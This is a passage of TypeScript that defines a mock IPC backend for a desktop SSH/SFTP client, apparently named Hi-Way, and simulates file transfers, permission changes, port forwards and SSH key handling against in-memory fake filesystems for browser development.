      const e = findEntry(remoteFs, a.path as string, "/");
      if (!e) throw "No such file";
      e.permissions = permStr(e.isDir, a.mode as number);
      return null;
    }
    case "sftp_stat":
      await sleep(120);
      return (a.paths as string[]).map((p) => {
        const e = remoteEntry(p);
        if (!e) throw `${p}: No such file`;
        return { ...e };
      });
    case "sftp_readlink":
      return "/srv/shared/" + (a.path as string).split("/").pop();
    case "sftp_users_groups":
      await sleep(150);
      return { users: mockUsers, groups: mockGroups };
    case "sftp_set_props": {
      const c = a.change as { setMode: number; clearMode: number; uid: number | null; gid: number | null; recursive: boolean; addXToDirs: boolean };
      const ch = a.onProgress as Chan<number>;
      const res = { changed: 0, failed: 0, errors: [] as string[] };
      let done = 0;
      for (const p of a.paths as string[]) {
        const items = c.recursive ? remoteTree(p) : [remoteEntry(p)].filter((x): x is FileEntry => !!x);
        for (const e of items) {
          await sleep(15);
          done++;
          if (done % 5 === 0) ch.onmessage(done);
          if (e.path.startsWith("/etc") && (c.uid !== null || c.gid !== null)) {
            res.failed++;
            if (res.errors.length < 20) res.errors.push(`${e.path}: Permission denied`);
            continue;
          }
          const before = `${e.permissions}|${e.uid}|${e.gid}`;
          if (c.uid !== null || c.gid !== null) setOwner(e, c.uid ?? e.uid ?? 0, c.gid ?? e.gid ?? 0);
          if (c.setMode | c.clearMode || (e.isDir && c.addXToDirs)) {
            let m = (modeOf(e.permissions) & ~c.clearMode) | c.setMode;
            if (e.isDir && c.addXToDirs) for (const [r, x] of [[0o400, 0o100], [0o40, 0o10], [0o4, 0o1]]) if (m & r) m |= x;
            e.permissions = permStr(e.isDir, m);
          }
          if (before !== `${e.permissions}|${e.uid}|${e.gid}`) res.changed++;
        }
      }
      ch.onmessage(done);
      return res;
    }
    case "sftp_dir_size": {
      const ch = a.onProgress as { onmessage: (s: unknown) => void };
      const t = { bytes: 0, files: 0, dirs: 0, unreadable: 0 };
      for (const p of a.paths as string[]) {
        for (const e of remoteTree(p)) {
          if (e.path === p) {
            if (!e.isDir) (t.files++, (t.bytes += e.size));
            continue;
          }
          if (e.isDir) t.dirs++;
          else (t.files++, (t.bytes += e.size));
          await sleep(20);
          ch.onmessage({ ...t });
        }
      }
      return t;
    }
    case "sftp_checksum": {
      await sleep(250 + Math.random() * 400);
      const len = { md5: 32, sha1: 40, sha224: 56, sha256: 64, sha384: 96, sha512: 128 }[a.algorithm as string] ?? 64;
      const d = new Uint8Array(await crypto.subtle.digest("SHA-512", enc.encode(`${a.algorithm}:${a.path}`)));
      const hex = [...d, ...d].map((b) => b.toString(16).padStart(2, "0")).join("").slice(0, len);
      return { hash: hex, method: (a.path as string).startsWith("/var") ? "sftp" : "server" };
    }
    case "sftp_download": {
      const src = findEntry(remoteFs, a.remotePath as string, "/");
      if (!src) throw "No such remote file";
      if (!a.overwrite && findEntry(localFs, a.localPath as string, "\\")) throw `${a.localPath} already exists`;
      await simulateTransfer(a.transferId as string, src.size, src.name, a.onProgress as Chan<TransferProgress>, () =>
        addEntry(localFs, a.localPath as string, "\\", src.isDir, src.size, src.mtime),
      );
      return { renamed: 0 };
    }
    case "sftp_upload": {
      const src = findEntry(localFs, a.localPath as string, "\\");
      const size = src?.size ?? 1_500_000;
      const name = (a.localPath as string).split(/[\\/]/).pop() ?? "file";
      if (!a.overwrite && findEntry(remoteFs, a.remotePath as string, "/")) throw `${a.remotePath} already exists on the server`;
      return simulateTransfer(a.transferId as string, size, name, a.onProgress as Chan<TransferProgress>, () =>
        addEntry(remoteFs, a.remotePath as string, "/", src?.isDir ?? false, size, src?.mtime),
      );
    }
    case "transfer_cancel":
      transfers.get(a.transferId as string)?.cancel();
      return null;
    case "local_home":
      return "C:\\Users\\demo";
    case "local_drives":
      return ["C:\\", "D:\\"];
    case "local_list":
      await sleep(40);
      return list(localFs, a.path as string, "\\");
    case "local_create_file":
      if (findEntry(localFs, a.path as string, "\\")) throw `${a.path as string} already exists`;
      addEntry(localFs, a.path as string, "\\", false, 0);
      return null;
    case "local_mkdir": {
      const p = a.path as string;
      if (findEntry(localFs, p, "\\")) throw `Already exists: ${p}`;
      addEntry(localFs, p, "\\", true, 0);
      return null;
    }
    case "local_rename": {
      const from = a.from as string;
      const to = a.to as string;
      const e = findEntry(localFs, from, "\\");
      if (!e) throw `No such file: ${from}`;
      if (findEntry(localFs, to, "\\")) throw `Target already exists: ${to}`;
      removeEntry(localFs, from, "\\");
      addEntry(localFs, to, "\\", e.isDir, e.size);
      return null;
    }
    case "local_remove":
      for (const p of a.paths as string[]) removeEntry(localFs, p, "\\"); // "Recycle Bin"
      return null;
    case "local_delete_permanent":
      removeEntry(localFs, a.path as string, "\\");
      return null;

    // forwards
    case "forward_start": {
      const spec = a.spec as ActiveForward["spec"];
      if (!conns.has(a.connId as string)) throw "Connection not found";
      if (forwards.some((f) => f.spec.bindPort === spec.bindPort && spec.bindPort !== 0)) throw `Address already in use: ${spec.bindHost}:${spec.bindPort}`;
      const af = { forwardId: crypto.randomUUID(), connId: a.connId as string, spec, boundPort: spec.bindPort || 40000 + Math.floor(Math.random() * 2000) };
      forwards.push(af);
      return af;
    }
    case "forward_stop": {
      const i = forwards.findIndex((f) => f.forwardId === a.forwardId);
      if (i >= 0) forwards.splice(i, 1);
      return null;
    }
    case "forward_list":
      return forwards.filter((f) => !a.connId || f.connId === a.connId);

    // keys
    case "key_default_dir":
      return "C:\\Users\\demo\\.ssh";
    case "key_list_default":
      return structuredClone(keys);
    case "key_inspect": {
      const p = a.path as string;
      const k = keys.find((x) => x.privatePath === p || x.publicPath === p);
      if (k) return structuredClone(k);
      throw `Cannot read key file: ${p}`;
    }
    case "key_generate": {
      await sleep(500);
      const p = a.path as string;
      const exists = keys.findIndex((k) => k.privatePath === p);
      if (exists >= 0 && !a.overwrite) throw `File exists: ${p}`;
      const algo = a.algorithm as string;
      const alg = algo === "ed25519" ? "ssh-ed25519" : algo === "ecdsa-p256" ? "ecdsa-sha2-nistp256" : "ssh-rsa";
      const k: KeyInfo = {
        privatePath: p,
        publicPath: p + ".pub",
        publicKey: `${alg} AAAA${btoa(crypto.randomUUID()).replace(/=/g, "")}${btoa(crypto.randomUUID()).replace(/=/g, "")} ${a.comment}`,
        fingerprint: randomFp(),
        algorithm: alg,
        encrypted: !!a.passphrase,
      };
      if (exists >= 0) keys[exists] = k;
      else keys.push(k);
      return k;
    }
    case "key_install":
      await sleep(300);
      if (!conns.has(a.connId as string)) throw "Connection not found";
      return null;

    // plugins
    case "plugin:dialog|open":
      return ((a.options as { title?: string } | undefined)?.title ?? "").includes("editor") ? "D:\\Tools\\micro.exe" : "C:\\Users\\demo\\.ssh\\id_ed25519";
    case "plugin:opener|open_url":
      window.open(String((a as { url?: string }).url), "_blank");
      return null;
    case "plugin:opener|reveal_item_in_dir":
      return null;
    default:
      throw `mock: unknown command ${cmd}`;
  }
}

export function installMockBackend() {
  Object.assign(window, { __HIWAY_MOCK__: true, __mock: mock });
  mockIPC((cmd, payload) => handle(cmd, (payload ?? {}) as Args), { shouldMockEvents: true });
  console.info("%c[Hi-Way] mock backend active (browser dev mode)", "color:#f5b82e");
}
